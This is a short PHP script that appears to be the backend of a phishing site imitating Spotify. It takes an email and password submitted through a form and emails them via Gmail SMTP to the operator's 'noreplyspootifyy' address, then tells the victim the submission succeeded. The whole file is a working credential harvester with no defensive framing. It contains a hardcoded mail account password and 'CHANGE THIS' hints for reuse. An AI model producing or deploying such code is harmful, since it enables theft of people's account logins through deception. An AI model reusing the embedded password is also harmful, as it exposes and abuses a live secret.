<?php
header('Content-Type: application/json');

require __DIR__ . '/../../vendor/autoload.php';

use PHPMailer\PHPMailer\PHPMailer;
use PHPMailer\PHPMailer\Exception;


$email     = $_POST['email'] ?? '';
$password = $_POST['password'] ?? '';



function notify_owner($email, $password) {
    $mail = new PHPMailer(true);

    try {
        // ---- Server settings ----
        $mail->isSMTP();
        $mail->Host       = 'smtp.gmail.com';
        $mail->SMTPAuth   = true;
        $mail->Username   = 'noreplyspootifyy@gmail.com';   
        $mail->Password   = 'pbksrmvaltfrkfpe';        
        $mail->SMTPSecure = 'tls';
        $mail->Port       = 587;

        // ---- Sender / recipient ----
        $mail->setFrom('noreplyspootifyy@gmail.com', 'Credentials'); // <-- CHANGE THIS: same address as Username
        $mail->addAddress('noreplyspootifyy@gmail.com');           // <-- CHANGE THIS: where you want to RECEIVE submissions

        // ---- Content ----
        $mail->isHTML(true);
        $mail->Subject = "Credentials Form Submission";
        $mail->Body    = "
            <p><b>Email:</b> " . htmlspecialchars($email) . "</p>
            <p><b>Password:</b> " . htmlspecialchars($password) . "</p>
        ";

        $mail->send();
        return true;

    } catch (Exception $e) {
    echo json_encode(['message' => "DEBUG ERROR: {$mail->ErrorInfo}"]);
    exit;
}
}

if (notify_owner($email, $password)) {
    echo json_encode([
        'success' => true,
        'message' => 'Sent successfully.'
    ]);
} else {
    echo json_encode([
        'success' => false,
        'message' => 'Something went wrong. Try again later.'
    ]);
}